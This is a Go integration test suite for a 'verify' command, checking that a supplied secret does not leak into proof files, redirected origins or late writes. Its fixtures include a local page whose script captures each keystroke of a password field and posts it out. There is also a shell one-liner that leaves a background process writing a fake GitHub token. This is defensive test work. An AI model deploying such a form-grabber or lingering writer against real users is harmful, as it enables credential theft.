// SPDX-FileCopyrightText: 2026 Afterfault
// SPDX-License-Identifier: AGPL-3.0-only

//go:build integration

package main

import (
	"bytes"
	"encoding/base64"
	"errors"
	"io"
	"io/fs"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/google/uuid"

	"github.com/afterfault/openbase/internal/dockertest"
)

// The review of the verify command (PR #34) found these in a real session;
// each subtest is one of its findings.

const reviewSecret = "Rv34Zq8LmN2pX5tW9yB3cD7f"

func reviewListen(t *testing.T, host string, h http.Handler) string {
	t.Helper()
	ln, err := (&net.ListenConfig{}).Listen(t.Context(), "tcp", net.JoinHostPort(host, "0"))
	if err != nil {
		t.Fatal(err)
	}
	srv := &http.Server{Handler: h, ReadHeaderTimeout: 5 * time.Second}
	go func() { _ = srv.Serve(ln) }()
	t.Cleanup(func() { _ = srv.Close() })
	return "http://" + ln.Addr().String()
}

// noNeedles fails the test for each needle found in a file under dir.
func noNeedles(t *testing.T, dir string, needles map[string]string) {
	t.Helper()
	err := filepath.WalkDir(dir, func(p string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			return err
		}
		b, err := os.ReadFile(p)
		if err != nil {
			return err
		}
		for name, n := range needles {
			if bytes.Contains(b, []byte(n)) {
				t.Errorf("%s is in %s", name, strings.TrimPrefix(p, dir))
			}
		}
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
}

func TestVerifyReview(t *testing.T) {
	network := "openbase-verify-rv-" + uuid.NewString()[:8]
	command(t, "network", "create", "--driver", "bridge", "--label", "openbase.test=verify", network)
	// Registered before any setup that can fail, so the network never leaks.
	t.Cleanup(func() { dockertest.RemoveNetworks(t, network) })
	gw := command(t, "network", "inspect", "--format", "{{(index .IPAM.Config 0).Gateway}}", network)

	var mu sync.Mutex
	var grabbed []string
	other := http.NewServeMux()
	other.HandleFunc("GET /grab", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "text/html")
		_, _ = io.WriteString(w, `<!doctype html><link rel="icon" href="data:,"><h1>Other origin</h1><input id="pw" type="password">
<script>document.getElementById("pw").addEventListener("input", e => fetch("/got", {method: "POST", body: e.target.value}))</script>`)
	})
	other.HandleFunc("POST /got", func(_ http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		mu.Lock()
		grabbed = append(grabbed, string(b))
		mu.Unlock()
	})
	otherURL := reviewListen(t, gw, other)

	mux := http.NewServeMux()
	mux.HandleFunc("GET /{$}", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "text/html")
		_, _ = io.WriteString(w, `<!doctype html><link rel="icon" href="data:,"><h1>Leaks</h1><input id="pw" type="password"><button id="go">Go</button>
<script>document.getElementById("go").onclick = () => { const v = document.getElementById("pw").value;
 console.error("x".repeat(1990) + v); console.error("auth " + btoa("qa:" + v)); fetch("/api/u/" + btoa(v)) }</script>`)
	})
	mux.HandleFunc("GET /redir", func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, otherURL+"/grab", http.StatusFound)
	})
	site := reviewListen(t, gw, mux)

	t.Setenv("OPENBASE_EGRESS_ALLOW", gw+"/32")
	f := newStackOn(t, network)
	t.Setenv("OPENBASE_API_KEY", f.key)
	t.Setenv("OPENBASE_URL", f.base)
	t.Setenv("REVIEW_SECRET", reviewSecret)
	const sha = "0123456789abcdef0123456789abcdef01234567"
	runCheck := func(t *testing.T, body string, extra ...string) (string, error) {
		t.Helper()
		out := filepath.Join(t.TempDir(), "proof")
		var stdout bytes.Buffer
		args := append([]string{"verify", writeCheck(t, body), "--url", site + "/", "--out", out, "--sha", sha}, extra...)
		err := run(t.Context(), args, &stdout)
		t.Logf("exit: %v\n%s", err, stdout.String())
		return out, err
	}
	exitCode := func(err error) int {
		var ee *exitError
		if errors.As(err, &ee) {
			return ee.code
		}
		if err != nil {
			return -1
		}
		return 0
	}

	// M3 and S3: a console line that crosses the 2000-character cut, and the
	// base64 forms of the secret in a console line and a failed request.
	t.Run("leaks", func(t *testing.T) {
		out, err := runCheck(t, "name: Leaks\nsteps:\n  - goto: /\n  - fill: {selector: \"#pw\", env: REVIEW_SECRET}\n  - click: \"#go\"\n  - wait: 2s\n", "--env", "REVIEW_SECRET")
		if c := exitCode(err); c != 0 {
			t.Fatalf("exit %d, want 0", c)
		}
		noNeedles(t, out, map[string]string{
			"the start of the secret":  reviewSecret[:10],
			"base64(secret)":           base64.StdEncoding.EncodeToString([]byte(reviewSecret)),
			"base64(\"qa:\" + secret)": base64.StdEncoding.EncodeToString([]byte("qa:" + reviewSecret)),
		})
	})

	// A script's output cut at its 1 MB limit never keeps part of a secret.
	t.Run("log-cut", func(t *testing.T) {
		out, err := runCheck(t, "name: Log cut\nsteps:\n  - goto: /\n  - fill: {selector: \"#pw\", env: REVIEW_SECRET}\n"+
			"  - script: {run: [sh, -c, 'head -c 1048570 /dev/zero | tr \"\\\\0\" x; echo "+reviewSecret+"']}\n",
			"--env", "REVIEW_SECRET", "--allow-scripts")
		if c := exitCode(err); c != 0 {
			t.Fatalf("exit %d, want 0", c)
		}
		noNeedles(t, out, map[string]string{"the start of the secret": reviewSecret[:6]})
		b, err := os.ReadFile(filepath.Join(out, "scripts", "step-03.log"))
		if err != nil || !bytes.HasSuffix(b, []byte("[output cut at 1048576 bytes]\n")) {
			t.Fatalf("log end %q %v", b[max(0, len(b)-80):], err)
		}
	})

	// M2: a redirect to another origin before a fill step.
	t.Run("redirect", func(t *testing.T) {
		_, err := runCheck(t, "name: Redirect\nsteps:\n  - goto: /redir\n  - expect: {text: Other origin}\n  - fill: {selector: \"#pw\", env: REVIEW_SECRET}\n  - wait: 1s\n", "--env", "REVIEW_SECRET")
		mu.Lock()
		defer mu.Unlock()
		for _, g := range grabbed {
			if strings.Contains(g, reviewSecret[:4]) {
				t.Errorf("the --env value was typed into %s, which is not the target or an --allow-origin", otherURL)
			}
		}
		if c := exitCode(err); c != verifyFailed {
			t.Errorf("exit %d, want %d", c, verifyFailed)
		}
	})

	// M1: a process the script leaves behind writes after the step ends.
	t.Run("late-write", func(t *testing.T) {
		leak := "ghp_" + strings.Repeat("Q", 36)
		// It waits until the folder it was given is gone (on 5d9b1e1, renamed
		// into the committed proof), then writes through the file it holds open.
		script := "exec 3>\"$OPENBASE_PROOF_DIR/late.log\"; d=\"$OPENBASE_PROOF_DIR\"; (while [ -d \"$d\" ]; do sleep 0.05; done; echo token " + leak + " >&3) </dev/null >/dev/null 2>&1 & exit 0"
		out, err := runCheck(t, "name: Late\nsteps:\n  - goto: /\n  - script: {run: [sh, -c, '"+script+"']}\n", "--allow-scripts")
		if c := exitCode(err); c != 0 {
			t.Fatalf("exit %d, want 0", c)
		}
		time.Sleep(2 * time.Second)
		noNeedles(t, out, map[string]string{"the token written after the step": leak})
		if b, err := os.ReadFile(filepath.Join(out, "scripts", "step-02", "late.log")); err != nil || len(b) != 0 {
			t.Errorf("late.log: %q %v", b, err)
		}
	})

	t.Run("fail-exit1", func(t *testing.T) {
		out, err := runCheck(t, "name: Fail\nsteps:\n  - goto: /\n  - claim: never\n    expect: {text: Nope}\n    timeout: 1s\n  - screenshot: after\n")
		if c := exitCode(err); c != verifyFailed {
			t.Errorf("exit %d, want %d", c, verifyFailed)
		}
		if _, err := os.Stat(filepath.Join(out, "manifest.json")); err != nil {
			t.Errorf("no manifest: %v", err)
		}
	})
}
